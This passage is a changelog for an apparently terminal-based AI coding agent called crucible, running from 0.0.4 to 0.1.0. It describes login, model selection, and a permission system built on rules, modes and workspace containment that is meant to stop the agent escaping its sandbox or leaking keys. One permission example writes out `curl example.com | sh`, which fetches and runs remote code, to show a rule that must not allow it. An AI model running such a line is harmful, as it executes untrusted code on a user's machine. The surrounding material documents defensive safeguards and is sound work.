### Added

- **`/model` names a few models you could be asking.** It said which one was in
  force and left you to go and look up how the vendor spells the others. It now
  lists a handful of the ones your provider serves, written as the line that asks
  for each. Only that provider's, because a name goes to whichever vendor your
  key belongs to — and a model the list does not carry is still named the way it
  always was.

- **`/model` on its own opens a panel.** The same list, standing where the prompt
  box was, walked with the arrows and taken with Enter, under the name of the
  model being asked now. Escape leaves it and changes nothing. A run with no
  keyboard to walk it gets the rows instead, as before.

### Fixed

- **A crucible waiting its turn to write a key waits long enough.** Two of them
  logging in at once take the file one after the other, and the one at the back
  gave up after a second and told you to try again. The wait is now sized for the
  queue rather than for the single rename it stands for.

## [0.1.0] - 2026-08-14

The version line moves from `0.0.x` to `0.1.x`. What it promises is unchanged —
configuration, session files and the command line may still change in any release
before 1.0, with no deprecation period — and every sentence that said so now says
`0.x` rather than naming the series it happened to be written in.

### Added

- **`/login` exists, and takes a key.** A run with no key has always said to use
  it, and there was no such command. `/login <provider>` now opens a box that
  draws a dot per character — never the command line, which would leave the key
  in your shell's history and in the process listing — and writes what it takes
  down for the next run. `/login` on its own stands a panel of the providers
  there are where the prompt box was, to walk with the arrows; a run with no
  keyboard to walk it gets those names as rows, with the variable each reads
  from.

- **`/logout` takes a key back out.** The same panel over what is actually
  there — the providers a key was written down for — or `/logout <provider>` for
  one of them by name. It reaches `~/.crucible/auth.json` and nothing else: a key
  exported into your shell is untouched and goes on winning, which is what the
  line under the answer says rather than leaving you to remember it.

- **A key can be written down instead of exported.** crucible reads
  `~/.crucible/auth.json` — a file only you can read — alongside the environment,
  so a machine you would rather not keep a key on the shell profile of can still
  be set up once. An exported variable still wins, and a file that cannot be read
  is a sentence under the welcome rather than a run that ends.

- **MoonshotAI is a provider.** `MOONSHOT_API_KEY` and `--model moonshot/…`
  reach Kimi over Chat Completions, which crucible had no reader for until now.
  One thing to know before setting it up: MoonshotAI issues a key against
  either the Kimi Code Console or the Open Platform and refuses it at the other,
  and nothing in the key says which. crucible asks the coding console; an open
  platform key sets `providers.moonshot.baseUrl` to `https://api.moonshot.ai/v1`.

### Fixed

- **A word that ends exactly on the last column no longer drops to the next
  row.** Wrapped prose gave up its final column on every row where the last
  word landed on the edge, which reads as ragged text in a narrow terminal.

### Documentation

- **crucible will not log in with a vendor's chat subscription, and the docs now
  say why.** A plan is sold scoped to that vendor's own software — accounts have
  been closed for pointing another program at one — so the login is not a gap
  waiting to be filled. A plan a vendor publishes for other programs is an API
  key and a `baseUrl`, which already work.

### Internal

- **The 400-line ceiling now blocks, and blocks everywhere.** It was a CI job
  that was never in the ruleset's required list, so a pull request over it
  merged with a red mark beside the button; six did. It is required now, and the
  branch a pull request targets no longer exempts it — a collecting branch was
  measured only when it asked for `main`, which measured the collection and
  never the pieces somebody actually read.

- **`whole-module` is a second way past the ceiling, for a module that only
  compiles whole.** `-D warnings` makes an unreached function a failed build, so
  a new provider or tool arrives exported and working or it does not build; where
  that floor is already over 400 lines, the only smaller pull request is one that
  lands the code without its tests. The test is whether an intermediate pull
  request would compile, not whether the change is large. `moves-only` is
  unchanged, and both stay visible on the pull request. Adding either now
  re-measures on its own — `labeled` is not one of the events a pull request
  workflow listens to by default, so until now the documented remedy did
  nothing until the next push.

## [0.0.17] - 2026-08-13

### Added

- **`providers.<name>.baseUrl` points a provider at a gateway.** For a proxy or
  a gateway speaking the vendor's protocol. It must be `https`, or `http` on
  `localhost` — the key rides in a header on every request, so the address is
  who receives it. Refused in `.crucible/config.json` for that reason, since
  that file travels to everyone who clones the repository.

### Internal

- The whole-screen tests now drive a real turn. A provider on a loopback port
  serves a canned event stream, which `baseUrl` made reachable, so the case that
  streams an answer taller than the window is finally the case that catches the
  defect the suite was written for — proven by putting that defect back.

## [0.0.16] - 2026-08-13

### Fixed

- **A piped prompt nobody could answer no longer reports success.** With no
  model configured, `echo … | crucible` said so and exited 0, which is what a
  script reads as "it worked". It now exits non-zero. Interactively nothing
  changes: `/model` is a key away, so the warning still leaves the session
  running.

### Internal

- `grep` and `glob` are pinned to not follow a symbolic link out of the
  workspace, and `grep`'s module says what that holds and what it leaves. The
  property was already true — the walk does not follow links — but it rested on
  a default nothing tested, and what a search reads goes back to the model.

## [0.0.15] - 2026-08-13

### Fixed

- **A rule allowing one thing no longer quietly allows another.** A verdict was
  reached about a call and then applied more widely than the call it was reached
  about; it is now bound to the sensitivity it was asked about, so an allow for
  a read cannot stand in for an allow for a write.

### Internal

- The renderer is watched on a real screen. A test starts the shipped binary on
  a pseudo terminal, sends keystrokes and asserts on the screen it drew — the
  only test that sees the arithmetic turning rows into a screen, since every
  other one is handed rows and never a terminal. It is what would have caught
  the box scrolling off the bottom before a release did.

- **`cargo run` starts crucible.** The bench probes under `src/bin/` are targets
  too, so cargo could not tell which binary was meant and refused to run any.
  `default-run` names the one a person means.

### Fixed

- **A session no longer starts on a log another crucible already holds.** The
  name came from a timestamp, so two crucibles started in the same directory in
  the same second opened the same file and appended into each other's
  transcript — and `--continue` then replayed one conversation made of two. A
  log is now created exclusively: the one that loses the race takes the next
  name rather than joining what it found.

### Fixed

- **A <kbd>Ctrl-C</kbd> at the very start of a turn is no longer lost.** The
  flag was cleared by the turn, on the turn's own thread, which left a window as
  wide as a thread takes to start: a press raised in it was wiped by the turn it
  was meant to stop. It is cleared by the thread that reads the keyboard,
  before the turn's thread exists, so the only hand that can raise it is the one
  clearing it.

### Added

- **`/model <name>` chooses the model and writes the choice down.** It goes to
  `~/.crucible/config.json` under the provider serving it, so the next session
  starts on it without the command line saying so.

- **crucible says when there is a newer release.** A line under the welcome
  names the version and how to get it, and says nothing at all when you are up
  to date. The check runs at most once a day, on a thread of its own, and
  nothing waits for it — so the answer is drawn the *next* time you start.
  `updates.check` set to `never` stops it contacting GitHub entirely.

- **`output.mouse` decides who the mouse belongs to.** Left `off`, the terminal
  keeps it: the wheel scrolls scrollback, dragging selects, the middle button
  pastes. Set to `click`, a click in the box places the cursor — and the wheel
  is a button too, so it stops scrolling until crucible exits. One trade with
  two ends, which is why it is a setting and not a default.

### Changed

- **There is no model built in.** crucible used to fall back to a Claude name
  whatever provider you had a key for, so `--model openai/` asked OpenAI for a
  model OpenAI does not serve. With nothing configured and nothing on the
  command line it now starts and says so, under the welcome, rather than
  picking on your behalf. `/model` or an API key variable is the way out.

- **The prompt box takes typing while a turn is running.** Raw mode is held for
  the length of the session rather than only while a line is being read, so
  what you type during an answer is there when the answer ends instead of being
  swallowed.

### Fixed

- **Authentication can fail where it is used, not only where it is looked up.**
  A credential that cannot be renewed reaches the turn as a failed turn with the
  reason on screen, so the session is still there to fix it in.

## [0.0.14] - 2026-08-13

### Added

- **A click in the prompt box places the cursor.** `Prompt::clicked` answers
  which character of the line a click landed on; a click on the border, the
  status row or the list above moves nothing rather than jumping to the nearest
  place inside. Nothing is wired to a mouse yet — reporting is opt-in, because
  turning it on takes the wheel away from the terminal.

### Changed

- **The prompt box grows downward instead of scrolling sideways.** A line longer
  than the terminal used to slide along one row, so the beginning of what you
  had typed was gone from the screen. The box now takes as many rows as the line
  needs, up to about half the window, and scrolls inside itself past that —
  keeping the cursor's row in view. A wrapped row carries a continuation mark so
  the fold is visible rather than guessed at.

### Internal

- A component's rows can be pictured against a file checked in beside it, so a
  test about what something *looks like* is reviewed as a screen rather than as
  a `vec!` of formatted strings. It is for pictures only: an invariant such as
  "no row is wider than the terminal" stays a property test, because a snapshot
  would assert the answer instead of the rule. `menu` is the first to use it.

### Fixed

- **The prompt box and the row under it never disappear.** The live tail was
  bounded by the whole window, so once a turn had written enough rows the tail
  plus the box came to more rows than the terminal has — and every frame erased
  lines the terminal had already taken, scrolling the box off the bottom. The
  tail is now bounded by what is left after the box, which is the only figure
  that keeps both on screen no matter how long the turn runs.

## [0.0.13] - 2026-08-13

### Fixed

- **OpenAI sessions that call tools work again.** A model that reasons before
  answering refuses function tools on Chat Completions outright — the request
  came back `Function tools with reasoning_effort are not supported for
  <model>`, naming an effort crucible never sent, because it is that model's own
  default. crucible speaks the Responses API now. The two answers were to turn
  the reasoning off or to move, and turning it off would have left every OpenAI
  session running a thinking model told not to think.

- **A cut answer is marked as cut where the model can see it.** The reason a
  turn stopped is recorded, and both wire protocols now put a line after the
  answer saying so. Without it the model reads its own half-sentence as a turn
  it chose to end, every time the transcript goes back.

### Changed

- **Other vendors serving an OpenAI-compatible API are no longer reached by the
  `openai` provider.** They implement Chat Completions and not Responses. One of
  them gets a provider of its own the day it is written; the seam is already the
  right shape, since a wire protocol is a module and nothing above the provider
  crate learns which endpoint answered.

### Fixed

- **A turn that was cut short no longer comes back looking finished.** The
  transcript kept what the model said and not why it stopped, so an answer ended
  by the token ceiling, a filter, a pause or <kbd>Ctrl-C</kbd> was replayed to
  the model as a turn it had chosen to end — on the next turn of that session,
  and on every turn of a continued one. The reason is recorded with the message
  and travels in the session log, and a cut answer is marked as cut when it goes
  back.

### Changed

- **The runner runs the tool the verdict was reached about.** It looked the name
  up from the call it was holding rather than from the proof, so the tool that
  ran and the tool a user was asked about were two values a call site had to
  keep in step by hand. The proof now carries the name, and there is nothing
  left to keep in step.

## [0.0.12] - 2026-08-13

### Fixed

- **A stop reason this build has never heard of is reported as unfinished.** It
  used to fall back to "the model finished", so the day a vendor adds a word to
  its list, an answer cut short would have arrived looking complete — the one
  failure a reader cannot catch for themselves. Being wrong about a turn that
  was fine costs a line of text; being wrong the other way costs the answer.

- **A proxy's own heartbeat no longer fails the turn.** An event under a name
  this build does not know can arrive with no data line at all, and it was read
  as a payload before the name was looked at — so empty text was parsed as JSON,
  and the turn died along with the answer already on screen. The name decides
  first now.

### Fixed

- **A refusal that never finishes arriving no longer wedges the turn.** The
  message under a refused response is read to the end so it can be shown, and a
  body that stalled with the connection still open was read forever — the turn
  sat there with nothing on screen explaining it. The read is bounded now; what
  arrived is reported, and a refusal that simply pauses mid-sentence is still
  read whole.

- **<kbd>Ctrl-C</kbd> lands while a model is thinking.** The socket read had no
  bound, so a provider that stopped sending mid-answer kept the turn inside it
  and the press waited for the next token — which might never come. The read is
  now bounded, comes back saying nothing arrived, and the turn checks whether
  you asked it to stop.

### Changed

- **A provider stream can say "nothing yet".** A read used to block until the
  provider spoke, so the cancel flag was only ever looked at between events —
  and a model that went quiet mid-answer held the turn on the socket for as long
  as it stayed quiet, with <kbd>Ctrl-C</kbd> waiting behind it. A read that
  brings nothing back is now a third answer alongside an event and an ending,
  handed to the caller so it can look at its cancel and ask again.

## [0.0.11] - 2026-08-13

### Fixed

- **A `grep` walk stops when the turn does.** The same as `glob`'s: a tree
  worth searching is a tree where <kbd>Ctrl-C</kbd> has to arrive, and nothing
  in the walk was watching. A search stopped partway reports what it had, and
  says so, including when it stopped inside a file it was reading.

- **`glob` holds no more paths than it will answer with.** Every path the walk
  found was kept and then sorted, so a pattern like `**/*` in a large tree built
  a list of everything before cutting it to the few hundred it would report —
  the memory was the size of the tree rather than the size of the answer. It now
  keeps only the lowest paths it has room for, which answers the same as sorting
  all of them, and its answer is bounded in bytes the way `grep`'s is.

- **A `glob` walk stops when the turn does.** A tree large enough to be worth
  walking is a tree where <kbd>Ctrl-C</kbd> has to arrive, and nothing in the
  walk was watching. What it had found before the stop is real and is reported,
  marked so the model does not read a prefix as the whole answer.

- **Containment holds against the tree changing underneath it, on Unix.** A
  check settles where a name led at the instant it ran, and anything else that
  can write into the workspace could move it after — replace a directory above
  the file with a link and the open followed it out. A proven path is now
  reached by walking down against descriptors already held, one component at a
  time, leaving no interval for a swap. Windows keeps the check on the last
  component; `workspace/open.rs` says what that leaves.
- **`grep` bounds its answer in bytes, not just in matching lines.** The limit
  was a count, and a count is not a promise about size: two hundred matching
  lines of four hundred characters is eighty kilobytes into the next request,
  against the thirty kilobytes a command's output is held to — and the caller
  that chose the two hundred is the model. The bytes now bound the answer, the
  count is a second and smaller limit on top, and a cut answer says it was cut.

- **Stopping a command stops the pipeline it started, on Unix.** Only the shell
  was signalled, and every other process on the line is a child of it — so they
  were reparented and kept running. `yes > /dev/null | cat`, timed out or
  cancelled, burned a core for the rest of the session with nothing left holding
  a handle to it. The signal now goes to the process group the command was
  given. Windows has no process group to signal and is unchanged: a killed
  command there still leaves what it started running, and still says so.

- **`edit` holds one open file for the read and the write.** It used to name the
  path twice, and the text it wrote was decided from the text it had read a
  moment earlier — so if the name was made to lead somewhere else in between,
  the change landed on a file nobody had looked at.

### Changed

- **A proven path becomes an open file in one place.** The tools no longer open
  by path themselves; they ask the value that carries the proof. What that open
  refuses is now stated once instead of at each call site, which is what lets it
  be strengthened once.

## [0.0.10] - 2026-08-13

### Fixed

- **The workspace can no longer supply the shell.** The shell was spawned under
  a bare name, resolved wherever the spawn happened — and a command runs with
  the workspace as its working directory. An empty element on the `PATH` means
  the current directory to everything that resolves a name, so a file called
  `sh` written into the tree would have read every command line after it,
  including ones you were asked about and allowed. The shell is now resolved
  once, to an absolute path, when the tool is built.

- **A command no longer inherits crucible's environment.** `env` and `printenv`
  are ordinary things for a model to run, and every variable crucible was
  started with — your provider key among them — came back as tool output, onto
  the screen and into the next request. A command is now started with a short
  list of what a program needs to run at all, plus whatever the `env` setting
  adds. A command that needs more is told about it there.

### Changed

- **`allowEdits` asks before every command.** It used to run a shell command
  unasked when the line had been read and every path in it found inside the
  working directory — a proof a symbolic link could undo after the fact, since
  a shell reopens those paths by name. The mode is now what its name says: the
  tools that change files change them, and anything that starts a process asks.
  A command you run constantly wants an `allow` rule, or `fullAccess`.

### Removed

- **The reach analysis.** crucible used to read a command line and work out
  whether everything it touched was inside the working directory, so that
  `allowEdits` could run some commands without asking. Nothing reads that
  answer now, and it could not be made sound: a shell reopens paths by name, so
  a symbolic link put there afterwards moved the write and nobody was asked.

## [0.0.9] - 2026-08-12

### Added

- **The cursor crosses a word at a time.** <kbd>Ctrl</kbd> or <kbd>Alt</kbd> held
  with <kbd>←</kbd> or <kbd>→</kbd> moves a word, and <kbd>Alt-B</kbd> and
  <kbd>Alt-F</kbd> do the same — so correcting the far end of a long line is no
  longer one arrow key per character. A word is a run of anything that is not a
  space, which makes a path one word.

### Changed

- **<kbd>Shift-Tab</kbd> into `fullAccess` takes effect on the press.** It used
  to go on screen and wait for <kbd>Enter</kbd> before it counted. The row under
  the box still says the mode and the box is still drawn in its colour, and the
  same key steps back out of it.

### Fixed

- **The transcript reads the model's markdown instead of printing it.** Headings,
  emphasis, inline code and fenced blocks lose their markers and are toned
  instead; the tone belongs to the row rather than to the text, so an answer
  wraps where it always did. Where there is no colour — a redirected run,
  `NO_COLOR`, `--color never` — every marker is left exactly where the model
  wrote it, so a piped answer is still a file of markdown.

- **A variable exported empty no longer outvotes the key beside it.**
  `ANTHROPIC_API_KEY=` is how a shell turns that provider off, and crucible
  counted it as a key held — so a machine with a real `OPENAI_API_KEY` beside it
  opened on `claude-sonnet-5` and then refused to start over the variable
  holding nothing. Only a variable holding a key picks the provider now. Where
  none does, a blank one still names itself in the refusal, as before.

- **The mode stays on screen while a turn is being written.** It used to leave
  with the box, so the longest stretch of a session was the one stretch that did
  not say what it was allowed to do. It now stands on its own row under the
  streaming answer, without the key hint the row under the box carries — nothing
  is reading a key until the turn ends. The row never reaches the scrollback:
  what stands there is a fact about the session rather than something that was
  said.

- **A session claim that could not be attempted no longer reads as a filesystem
  with no locks.** Where the `.lock` file beside a log could not be made at all,
  `--continue` went ahead as though the check had run and found nothing, which
  is the one case the check exists for. It stops with `could not claim the
  session log …` instead, having read nothing and changed nothing. A filesystem
  that genuinely has no locks is unaffected.

- **The welcome screen spells the program's name.** The `B` of the wordmark was
  drawn as a second `E`, so the first thing on screen read `CRUCIELE`. Nothing
  else moved: the mark is the same three rows and the same width.

- **`crucible` with no `--model` now asks the provider whose key you hold.** It
  went to Anthropic whatever the machine had, so a session set up with only
  `OPENAI_API_KEY` ran against a provider there was nothing to authenticate
  with. Exactly one key set picks that provider; both set, or neither, is
  Anthropic as before.

- **A model named nowhere is now the one that provider serves.** The fallback
  was one Claude name for every provider, so `--model openai/` with nothing
  configured asked OpenAI for a model OpenAI does not have. `anthropic` falls
  back to `claude-sonnet-5` and `openai` to `gpt-5.6-terra`. A run that named a
  model, or configured one, is unaffected.

- **<kbd>Enter</kbd> runs the command the open list is pointing at, rather than
  the letters typed.** One row is marked and <kbd>↑</kbd> and <kbd>↓</kbd> move
  the mark, so any command runs from the letters that name it without the rest
  being typed. A name typed in full runs that command rather than a longer one
  beginning the same way.

- **<kbd>Ctrl-C</kbd> against an empty prompt no longer ends the session on its
  own.** The first press says `press ctrl-c again to leave` under the mode; a
  second one within two seconds leaves. Any other key in between takes the offer
  back. A line being typed is still thrown away by the first press, as before.

### Internal

- `scripts/check.sh` refuses a merge conflict marker in any tracked file, and
  runs that scan first. A resolution that missed a line is caught by the
  compiler in a `.rs` file and by nothing at all in a changelog or a workflow;
  one reached `main` through five green jobs.

## [0.0.8] - 2026-08-12

### Added

- **A prompt is typed into a box, with the mode in force written under it.** The
  line is drawn as it arrives — the arrows, home, end, backspace, and a window
  that follows the cursor along a line wider than the terminal. A run whose
  input or output is redirected has no box and reads whole lines as before.

- **<kbd>Shift-Tab</kbd> steps the permission mode while you type.** `ask`, then
  `allowEdits`, then `fullAccess`, then round again, with the row under the box
  and the colour of the box itself saying which is in force. Stepping into
  `fullAccess` waits to be confirmed; the rules you wrote and anything already
  allowed for the session are untouched either way. `--continue` still starts
  from the configured mode rather than the stepped one.

- **A session opens with a welcome screen rather than two lines.** The release,
  the model and the working directory sit beside what the prompt reacts to. It
  fits itself to the terminal: two columns at eighty and above, one below that,
  and no frame at all under forty-six.

- **The welcome screen lists what was worked on in this directory.** The last
  few sessions started here, newest first, each with what it was first asked and
  how long ago it began. Reading them costs the same on a machine that has held
  crucible for a year as on one that installed it today: the names give the
  order, and only the newest few files are opened.

- **`output.glyphs` picks the characters crucible draws with.** `ascii` for a
  terminal whose font has no box drawing, where borders would otherwise show as
  hollow squares. `unicode` is the default and nothing detects it — a missing
  glyph is invisible to the program, so it is asked for.

- **`CRUCIBLE_CODE_CLEAR_SCREEN` empties the terminal before crucible draws.**
  Set it to `true` in `env`, or in the shell, to start from a bare screen and an
  empty scrollback. Off by default and ignored when output is redirected; a
  value that is not `1`, `true`, `0` or `false` is refused, naming the file and
  the line.

- **A session another crucible has open is refused rather than continued.**
  `--continue` in a second terminal in the same directory stops with `… is open
  in another crucible`, having read nothing and changed nothing. Two crucibles
  *starting* there are unaffected: they are two sessions, each recording its own
  log.

- **Commands: `/help`, `/model`, `/mode`, `/resume`, `/clear` and `/exit`.**
  Typing `/` opens the list above the box, filtered as you type, so the box and
  the mode under it stay where they are. `/mode allowEdits` names a mode
  outright instead of stepping to it. A command is answered without asking the
  provider and does not enter the transcript; a line that only looks like one —
  `/etc/hosts is wrong` — is still a prompt.

- **`/clear` forgets the transcript without ending the session.** The next
  prompt is the first the model sees, and the turns before it are not sent or
  paid for again. The same session, log and permission answers carry on, and the
  screen is left alone — what is above the box belongs to the terminal.

- **`/resume` switches to an earlier session in this directory without
  restarting.** It lists the last nine, newest first and numbered, and `/resume
  2` picks that one up: the session you were in is closed and stays readable,
  and the named one's transcript comes back. What it was allowed for the rest of
  that session is forgotten; the mode and your configured rules carry on.

- **`crucible_tui::cut` and `crucible_tui::clip`, the display-column count the
  renderer itself uses.** `cut` says where a string reaches a given number of
  columns — a wide character taking two, a combining mark none, a tab reaching
  its stop, and an emoji presentation selector taking the column it widens by —
  and `clip` returns that much of it. Anything composing a row of its own now
  measures it the way the tail that wraps it does.

### Changed

- **The session log format is version 2, so 0.0.7 logs cannot be continued.**
  `--continue` refuses them by name — `… was written by a different version of
  crucible` — and the welcome screen leaves them out of what was worked on here.
  Nothing is deleted or migrated; the files stay where they are.

- **<kbd>Ctrl-C</kbd> at the prompt throws the line away rather than ending
  crucible.** Pressing it again on an empty box leaves, as <kbd>Ctrl-D</kbd>
  does. During a turn it is the signal it always was.

- **A window resized during a redirected run flushes what is live.** `crucible >
  out.txt` used to drop the rows still in the live region, losing that much of
  the answer. They are written out instead, which puts a line break in the file
  where the resize happened.

### Fixed

- **`grep` keeps the matches it found in a file it could not finish reading.**
  One line that is not text used to discard every match already found in that
  file — often leaving `nothing matched`. The matches are reported, and a note
  names the files the search stopped partway through, so a gap in the answer is
  visible rather than silent. Files that could not be opened at all are named by
  that note too, where before they were passed over without a word.

- **A recursive delete is asked about even where it cannot leave the tree.**
  `rm -r` inside the workspace used to be allowed by the same reasoning that
  allows `rm` on one file. The flag that makes it recursive is now what puts it
  in front of you.

- **A narrow terminal no longer draws over the line above.** A tail one or two
  columns wide could emit a row wider than itself, and the renderer moves back
  over the width it counted. Anything that cannot fit in a row is dropped.

- **A permission rule that could not be saved leaves nothing behind.** When
  replacing the file failed, a `.writing.<pid>` copy of the whole document
  stayed in `.crucible`. It is removed; the error you see is unchanged.

- **Damage in the middle of a session log stops `--continue` rather than
  truncating the log to it.** A line this build cannot read with turns recorded
  after it is refused and the file is left as it is. Damage at the end still
  costs that line and nothing else.

- **A write to the log that fails part-way through cannot weld two lines
  together.** The next line written starts a line of its own, so a failed write
  costs the line it was on rather than the one after it as well.

- **A turn's tool calls are recorded before the tools run.** A turn that stopped
  between the model asking for a tool and the result arriving left a log whose
  last word was the prompt, so continuing it re-read files it had already
  edited.

- **An answer cut off mid-stream stays in the transcript.** Those deltas were on
  screen already, and a transcript without them is one the user and the model
  disagree about.

- **A log whose first line was never finished is passed over.** It holds no
  turns and names no workspace, and `--continue` used to append to it — after
  which nothing could find the session at all.

- **`write` takes an absolute path.** The directories a path needs are made by
  walking its parents, and the walk began at the filesystem root, so every
  absolute path was refused — including every path into a directory named by
  `permissions.extraDirectories`, which can only be named absolutely.

- **`glob` finds files in a directory reached through
  `permissions.extraDirectories`.** It reported nothing there while `grep`
  searched the same directory happily.

- **`bash` output is bounded as it is read, not only when it is reported.** A
  command producing gigabytes filled memory with bytes that were always going to
  be discarded. What the model sees is unchanged: the two ends, and how much was
  cut from between them.

- **`grep` stops at a binary file.** A vendored font or `.so` that happens to be
  valid UTF-8 was searched line by line, and those lines went back to the model
  with NUL bytes in them.

- **`read` has a ceiling on `limit`.** A large enough number pulled a whole
  vendored bundle into the transcript in one call. The notice on a truncated
  read already says how to ask for the next page.

- **`su` and `doas` are treated as wrapper programs, like `sudo`.** A command
  using one is asked about every time and no narrow rule covers it: `bash(su *)`
  reads as a rule about `su` and would have authorised every program on the
  machine.

- **A keep-alive with no payload no longer fails the turn.** Some proxies send
  one while the model is thinking; it was read as a payload that would not
  parse, discarding the answer that had already arrived. Both wires.

- **Tool call arguments are assembled onto the call they belong to.** Arguments
  arriving under an index other than the open call's, and a call announced with
  an id but no name, are refused on both wires instead of being folded into
  whichever call was open — which is one tool running on another tool's
  arguments.

- **A resize that changes only the height is noticed.** The live region is
  bounded by the height as much as by the width, and only the width was being
  watched.

- **Text is measured in display columns wherever it is wrapped or shortened.** An
  emoji presentation selector counted as no column left a drawn row a column
  short — one the terminal then wrapped itself, after which the next frame
  erased the wrong lines. The binary's `!` notices were clipped by counting
  characters instead: `日本語` came back at twice the width asked for, `⚠️` was
  cut early enough to part a character from the selector that widens it, and the
  ellipsis was added past the budget rather than taken out of it.

- **`.crucible/config.local.json` keeps its permissions when `always` writes to
  it.** The file is replaced by a rename, so one narrowed to `600` came back at
  whatever the account creates a file as — on the file that says what may run
  without being asked.

- **A terminal that fails mid-turn no longer detaches the thread writing the
  log.** The failure is held until the turn is over, so everything queued reaches
  the disk before crucible exits.

## [0.0.7] - 2026-08-10

### Added

- **Seven platforms.** Linux, macOS and Windows on x86-64 and ARM64, and FreeBSD
  on x86-64, each built on a machine of its own architecture. Windows is a real
  target rather than one that merely compiles: a session log is held private with
  an access control list, the home directory falls back to `USERPROFILE`, and the
  `bash` tool runs commands through an `sh.exe` — Git for Windows carries one, and
  the tool says what to install when there is none.

### Changed

- **An artifact is named for its platform rather than its target triple.**
  `crucible-0.0.7-linux-x86_64.tar.gz`, with no `v` in it, in place of
  `crucible-v0.0.6-x86_64-unknown-linux-gnu.tar.gz`. One `SHA256SUMS` covers the
  release instead of a `.sha256` beside each archive. Anything that fetches a
  release by name needs updating.

### Fixed

- **`--continue` works on Windows.** Trimming the last line of a log needs a
  handle that may rewrite the file, which an append handle is not granted there,
  so continuing any session failed.

- **A rule remembered on Windows matches the file it was minted from.** An
  `always` answer about `src\main.rs` wrote a rule with the separator escaped as
  a character it is not, so the same question came back next turn. Paths are
  spelled with `/`, which is what the pattern language has.

- **A rule naming an absolute path matches on Windows.** A resolved path carries
  the extended-length spelling, `\\?\C:\...`, which `deny read(C:/Users/you/**)`
  was never going to match. A rule that reads as protection and is none is worse
  than no rule.

- **`grep` and `glob` name a file the way a rule about it is written.** They
  reported Windows paths with the separator a rule cannot carry, so a rule
  written from what a search printed matched nothing.

- **`permissions.extraDirectories` takes a Windows path.** An entry is judged
  absolute by what the platform it runs on calls absolute, rather than by a
  leading `/` that only some platforms use.

- **A session log is born with the access control list that closes it.** The
  list came down from the directory, so there is no moment in which a log exists
  carrying what the user profile hands Administrators and SYSTEM.

## [0.0.6] - 2026-08-10

The answers that outlast the question. `always` writes the rule into the file
git ignores, so the next session starts already knowing — and `allowEdits`
stops asking about the commands it can prove change nothing outside the
workspace.

### Added

- **`always` writes the rule down.** Answering `a` at a permission question now
  puts an `allow` rule for that exact call into `.crucible/config.local.json` —
  the layer git ignores — so the next session starts already knowing. The rule
  is the narrowest one that covers the call, with any `*` in the command or the
  filename escaped rather than left to widen it, and the line under the question
  names both the rule and the file it went into. Everything already in that file
  stays byte for byte, including settings crucible has no name for.

  Calls no rule can describe — a command line that is several commands, or one
  whose text does not say what will run — are not offered `always` at all, and
  typing it there refuses rather than quietly granting a session. A file that
  cannot be written costs the rule and nothing else: the call runs, the session
  stops asking, and the rule is printed so it can be pasted in by hand.

- **`*` where a rule names a tool means every tool.** `deny *(.env)` is the
  whole of it in one line, rather than one rule per tool that can reach the
  file. It is the reading `*` already had inside the brackets, now in both
  positions.

### Changed

- **`allowEdits` now runs a command that only changes files in the workspace.**
  A `mkdir` is the same change to the same tree whether `write` made it or a
  shell did, and stopping to ask about one while waving the other through was a
  distinction nobody who typed `allowEdits` had made. The mode now runs a `bash`
  call when the line is one simple command, the program is `mkdir`, `rmdir`,
  `touch`, `rm`, `cp` or `mv`, every flag is one that carries no value of its
  own, and every path in it resolves inside the workspace after symbolic links.
  Everything else asks exactly as before, including a glob or a `~`, which the
  shell rewrites into a path that was never checked. This is not a list of safe
  commands — `rm -rf src` is on it — but a list of ones whose reach can be
  established; a `deny` rule still holds over all of them, and `ask` still asks.

- **`a` at a question now means `always`, and `s` means the session.** The
  session-long yes has moved to its own letter, because the two are different
  promises and one of them now writes a file. A finger that types `a` out of
  habit grants more than it used to — the same call, but until you delete the
  rule rather than until crucible exits. The prompt spells both out every time.

### Fixed

- **A tool spelled with a capital is the same tool.** `Bash(*)` used to parse
  into a rule about a second tool by that name and match nothing — accepted,
  written down, and silently protecting nothing. Tool names are now compared
  without regard to case.

- **A `deny` rule about a file now stops a search from reading it.** `grep` and
  `glob` are settled once, about the directory they walk, so a rule naming a
  file below it never spoke about the call — and `deny grep(private/**)` handed
  back that file's lines anyway. The rules that end a read now travel with the
  proof the call may run, and a walk skips a file they name before opening it.
  A rule still names one tool, so `deny read(private/**)` does not bind `grep`.

## [0.0.5] - 2026-08-10

The permission model. What used to be decided one question at a time can now be
written down as rules and a mode — and one thing now cannot happen at all,
whatever is written.

### Added

- **Permission rules.** `permissions.allow`, `permissions.ask` and
  `permissions.deny` hold standing statements like `read(src/**)`,
  `bash(cargo test)` and `edit(.git/**)`. The kind decides which wins — `deny`
  beats `ask` beats `allow`, whatever the patterns look like — so a deny list
  reads on its own as the list of things that cannot happen. A command rule is
  matched against each simple command a line decomposes into, and an `allow`
  fires only when every part is covered: `git status; curl example.com | sh`
  is not granted by a rule about `git`. Rules reach reads too — `deny
  read(.env)` refuses silently, in every mode — and rule lists concatenate
  across configuration layers, so a checked-in file can never cancel what your
  home file denies.
- **Modes.** `permissions.mode` is `ask`, `allowEdits` or `fullAccess`, and
  decides exactly one thing: what happens to a call no rule mentions.
  `allowEdits` changes files without asking and still asks before running
  anything; `fullAccess` asks about nothing — which leaves `deny` rules as the
  only no there, deliberately. The mode in force is written on every prompt
  line, so which kind of session this is never depends on what you remember
  starting.
- **`permissions.extraDirectories`** names directories outside the working
  directory, by absolute path, for the file tools to reach. Reach is not
  permission: a write there still prompts under `ask`, and only an absolute
  rule pattern can name one.
- **No tool can write the permission configuration.** `config.json` and
  `config.local.json` under any `.crucible` directory are refused to every
  file tool, in every mode, under every rule. A single write there could allow
  everything from the next start on, so the refusal does not rest on the files
  it defends.
- **Five documentation pages under `docs/permissions/`**: the question, the
  rules, the modes, the directories, and what an allow rule really grants —
  including the wrapper programs no `allow` can cover, and the ordinary
  programs that are shells in disguise.

### Changed

- **A rule's no is not your no.** A call a `deny` rule refuses fails and the
  turn carries on; the model is told the policy is standing and works around
  it. Your `n` at a question still ends the turn, so a model cannot reshape a
  refused question until one shape gets a yes.
- **`always` on a command remembers the whole command.** Agreeing to
  `cargo test` no longer also covers every later `cargo` command — `cargo
  build` asks its own question. Standing permission for a family of commands
  is what an `allow` rule is for.

### Internal

- Every tool now runs on an `Approved` — the call and the proof it was
  permitted, one value with private fields — so the arguments a tool runs on
  cannot drift from the ones a verdict was reached about.
- The configuration schema gained the `permissions` block, and the gate parses
  every `examples` entry in it with the same parser the program uses.
- Files with a single owning module moved into that module's directory across
  every crate; nothing about behaviour changed.

## [0.0.4] - 2026-08-09

Documentation only. Nothing about the program changed — but `docs/` is about to
